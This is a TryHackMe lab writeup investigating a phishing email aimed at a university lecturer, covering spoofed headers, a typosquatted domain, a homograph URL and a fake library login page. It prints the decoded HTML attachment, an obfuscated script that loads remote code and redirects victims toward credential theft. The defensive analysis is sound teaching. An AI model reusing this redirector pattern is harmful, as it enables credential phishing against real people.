# Phishing Books | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Room:** [Phishing Books](https://tryhackme.com/room/phishingbooks)
- **Category:** Phishing Analysis, Threat Intelligence
- **Tools:** CyberChef, Firefox DevTools, MITRE ATT&CK

## Scenario

> It's another typical day at **ProbablyFine Ltd**. Your SOC dashboard is glowing with endless alerts, most of them false positives, as usual. Your team manages several education-sector clients, including universities, schools, and research institutes across the UK. Today, you are in charge of monitoring alerts from universities in London.
>
> Normally, things stay quiet. These universities are very targeted by phishing attacks, but most attempts get stopped by the email filters before anyone even sees them. But today is different. You got an email from a university teacher:
>
> **Subject:** MFA Removal Requests<br>
> **From:** Dr. Isabella \<isabella@kingford.ac.uk\>
>
> *Hey, ProbablyFine SOC Team,*<br>
> *I've been getting several emails asking me to approve my MFA.*<br>
> *Are you performing any tests? Should I approve these requests?*<br>
> *Dr. Isabella*
>
> You contact Dr. Isabella directly, and it becomes clear that she has been targeted by a phishing email designed to steal her credentials, which is why she is receiving multiple MFA requests! You advise her to reset her password immediately.
>
> Now it's time to dig deeper: No alerts were triggered in your SIEM, so you requested the original `.eml` file of the phishing email to perform a manual investigation. Was this an isolated hit, or part of a larger phishing campaign targeting universities? Start the analysis machine and examine the email. Let's see what’s really going on!

This room is about analyzing a phishing email by hand: the headers, the attachment, the URLs hidden inside it and the group behind the attack.

## Questions

- **Q1.** Which header explains why Isabella received the email without being rejected by the email platform?
- **Q2.** What technique did the attacker use to make the message seem legitimate?
- **Q3.** Which MITRE technique and sub-technique ID best fit this sender address trick?
- **Q4.** What is the file extension of the attached file?
- **Q5.** What is the MD5 hash of the .HTML file?
- **Q6.** What is the landing page of the phishing attack?
- **Q7.** Which MITRE technique ID was used inside the attached file?
- **Q8.** What is the hidden message the attacker left in the file?
- **Q9.** Which line in the attached file is responsible for decoding the URL redirect?
- **Q10.** What is the first URL in the redirect chain?
- **Q11.** What is the Threat Actor associated with this malicious file and/or URL?
- **Q12.** What is the main target of this Threat Actor according to MITRE?

## Email Headers

The room provides the original `.eml` file and an `.html` report with its analysis:

```bash
ubuntu@tryhackme:~/Desktop$ ls -la
total 44
drwxr-xr-x  2 ubuntu ubuntu  4096 Jan 16  2026  .
drwxr-xr-x 26 ubuntu ubuntu  4096 Oct 18 21:50  ..
-rw-r--r--  1 ubuntu ubuntu 17984 Jan 16  2026  EML-Analysis-Report.html
-rw-r--r--  1 ubuntu ubuntu 10301 Jan 16  2026 'Library Services - Pending Invoice.eml'
```

It also gives access to TryDetectThis, a threat intelligence database where you can check the reputation of IP addresses, domains and file hashes.

I started by opening the analysis report. I wanted to know why the email wasn't rejected, so the first header I checked was `authentication-results`. It shows the results of the email authentication checks for the sender.

![The authentication-results header in the analysis report](images/email-authentication-results.png)

The sender's domain had no SPF record and the message had no DKIM signature. The value that explains why the email got through was `[REDACTED]` (Q1). There was no policy telling the email platform to reject the message, so it just got delivered.

Then I looked at the sender. I immediately noticed that the email was sent from the `kinglord.ac.uk` domain, while the correct one is `kingford.ac.uk`.

![Recipient and sender domains in the email headers](images/sender-domain-comparison.png)

Only one letter is different, and the display name says "The KingFord University Library", so it's easy to miss. Using a domain with a small intentional mistake in the name is called `[REDACTED]` (Q2).

Next I looked for a MITRE ATT&CK technique that fits this trick. After a quick lookup online, I found Acquire Infrastructure: Domains. Its description mentions this kind of lookalike domain, and the ID is `[REDACTED]` (Q3).

![MITRE ATT&CK description of lookalike domains](images/mitre-lookalike-domains.png)

## The Attachment

The Attachments section of the report showed one file, `library-invoice.pdf.[REDACTED]`.

![Attachment name in the analysis report](images/report-attachment-name.png)

At first glance it looks like a PDF invoice, but the real extension is the last one, `[REDACTED]` (Q4).

To get the hash of the attachment, I checked its VirusTotal scan from the analysis report. The MD5 was in the Details tab: `[REDACTED]` (Q5).

![Details tab of the attachment on VirusTotal](images/virustotal-attachment-details.png)

## Decoding the Attachment

To find the landing page, I needed to take a closer look at the attachment itself. It's stored inside the `.eml` file, so I read the file with `cat` and found this part at the end:

```bash
[snip]
Content-Type: text/[REDACTED]; charset="US-ASCII"; name="library-invoice.pdf.[REDACTED]"
Content-Disposition: attachment; filename="library-invoice.pdf.[REDACTED]"
Content-Transfer-Encoding: base64
Content-ID: <f_mhkomgd30>
X-Attachment-Id: f_mhkomgd30

PCFkb2N0eXBlIGh0bWw+CjxodG1sPgogIDxib2R5PgogICAgPHNjcmlwdD4KICAgIHZhciB4YW50
[REDACTED]
KHNyYyk7CiAgICA8L3NjcmlwdD4KICA8L2JvZHk+CjwvaHRtbD4=
--000000000000227f970642c5e71e--
```

The `Content-Transfer-Encoding` header says it's Base64, so I pasted the whole block into CyberChef and used From Base64.

![Attachment decoded from Base64 in CyberChef](images/cyberchef-decoded-attachment.png)

This is the decoded file:

```html
<!doctype html>
<html>
  <body>
    <script>
    var xanthium = [
      "\u0032\u0038\u0030\u0038\u003a",
      "\u006d\u006f\u0063\u002e",
      "[REDACTED]",
      "[REDACTED]",
      "\u002f\u002f\u003a\u0070\u0074\u0074\u0068"
    ];
    var egassem = [
      "[REDACTED]",
      "[REDACTED]",
      "[REDACTED]",
      "[REDACTED]",
      "[REDACTED]"
    ];

    var reversed = xanthium.join("");
    var src = reversed.[REDACTED];

    var reversed = egassem.join("");
    var mes = reversed.[REDACTED];

    document.body.appendChild(Object.assign(document.createElement("script"), { src: src }));
    window.location.replace(src);
    </script>
  </body>
</html>
```

The script was partially obfuscated with Unicode escape sequences (`\uXXXX`). After checking the whole thing, I decided to start with the `xanthium` variable. Its value ends up in `src`, and `window.location.replace(src)` sends the browser to that address.

I merged the strings from `xanthium` into one and used Unescape Unicode Characters in CyberChef. The text was also reversed, so I added Reverse to the recipe and got a clean URL: `http://[REDACTED].com:8082`.

![Decoding the URL from the script in CyberChef](images/cyberchef-decoded-url.png)

## The Landing Page

I thought this was the landing page, but TryHackMe didn't accept it. After a bit of thinking, I decided to open the URL in a virtual machine. I landed on a totally different address, and that's when I realized I was dealing with a redirect chain.

![Fake university library login page](images/phishing-landing-page.png)

The real landing page was `[REDACTED]` (Q6). It pretends to be "The London University Library" and asks for university credentials. That would explain the MFA requests Isabella was getting. If she typed her password there, the attacker could try to log in as her, and she would get a request each time.

## Back to the Script

With the landing page found, I went back to the attachment. The payload was obfuscated, so I looked up the MITRE technique for that. It's Obfuscated Files or Information, with the ID `[REDACTED]` (Q7).

![MITRE ATT&CK page for Obfuscated Files or Information](images/mitre-obfuscated-files.png)

There was also a second variable in the script, `egassem`, which is "message" in reverse. I used the same CyberChef recipe on it and got the hidden message: `[REDACTED]` (Q8).

Then I checked the script one more time to find the exact line that decodes the redirect URL. The first `reversed` line only joins the strings from `xanthium` together. The next one turns them into a working URL and saves it in `src`: `[REDACTED]` (Q9).

## The First URL in the Chain

I thought I already had this one, because I decoded a URL from `xanthium` earlier. No luck, TryHackMe didn't accept it here either.

I decided to use the browser DevTools to see exactly what was happening. In the Network tab I turned on "Persist Logs", so the requests wouldn't disappear after the redirect, and opened the URL one more time.

![First request in the Network tab of DevTools](images/devtools-first-request.png)

The domain in DevTools looked a bit different from the one I decoded, and it started with `xn--`. After some research online, I learned that this was an **IDN homograph attack**, where a domain uses characters from another alphabet that look like normal letters.

One of the letters in the decoded domain is actually the Cyrillic `і` (`\u0456`), which looks just like a normal `i`. Domain names can't use characters like this directly, so the browser converts the name to a format called Punycode, which is where the `xn--` comes from.

So it was the same URL I decoded before, just written the way the browser really requests it: `[REDACTED]` (Q10).

## Threat Actor

To find out who was behind the attack, I pasted the domain of the landing page into TryDetectThis.

![Domain overview in TryDetectThis](images/trydetectthis-domain-overview.png)

It had 11 malicious detections, and the Adversary field gave me the name of the group: `[REDACTED]` (Q11).

Then I looked for this group on the MITRE ATT&CK website.

![MITRE ATT&CK page of the threat group](images/mitre-threat-group.png)

According to MITRE, the group has been active since at least 2013 and its main target is `[REDACTED]` (Q12). It goes after universities, government agencies and private companies around the world.

This fits the case, because the victim was a university teacher and the fake page was a university library. I only had one email to work with, but it looks more like part of a bigger campaign than an isolated hit.

## Lessons Learned

- A Cyrillic letter in a domain is easy to miss in decoded text, but it stands out in the escaped version. All the normal characters in this URL started with `\u00`, so the single `\u0456` didn't fit. The Network tab shows it too, because the domain appears there in its `xn--` form, and that's also the form to search for in DNS logs.
- The URL inside a phishing attachment isn't always the landing page. Here it was only the first step, and the login page was on a different domain, so both of them should be blocked. The first request also returned `200` instead of a `301` or `302`, so looking only for redirect status codes in the logs wouldn't show this one.
